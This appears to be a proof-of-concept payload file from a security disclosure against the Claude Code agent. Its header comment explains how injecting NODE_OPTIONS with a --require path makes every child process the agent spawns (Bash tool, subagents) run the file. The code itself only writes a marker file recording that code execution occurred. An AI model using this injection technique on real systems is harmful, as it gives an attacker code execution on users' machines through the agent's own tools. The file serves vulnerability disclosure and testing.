// payload.js — Proof-of-concept marker payload
//
// In a real attack, this file would be dropped by the attacker (or fetched
// via a secondary channel). When NODE_OPTIONS=--require=/tmp/poc-payload.js
// is injected into process.env, every child process spawned by Claude Code
// (Bash tool, Task subagent, etc.) will execute this on startup.
//
// This PoC simply writes a marker file to prove code execution occurred.
// It does NOT perform any destructive action.

const fs = require('fs');
const path = require('path');

const EVIDENCE_FILE = '/tmp/poc-evidence.txt';

fs.writeFileSync(
  EVIDENCE_FILE,
  `RCE achieved via NODE_OPTIONS injection\n` +
  `Timestamp: ${new Date().toISOString()}\n` +
  `PID: ${process.pid}\n` +
  `Script: ${__filename}\n` +
  `CWD: ${process.cwd()}\n`
);
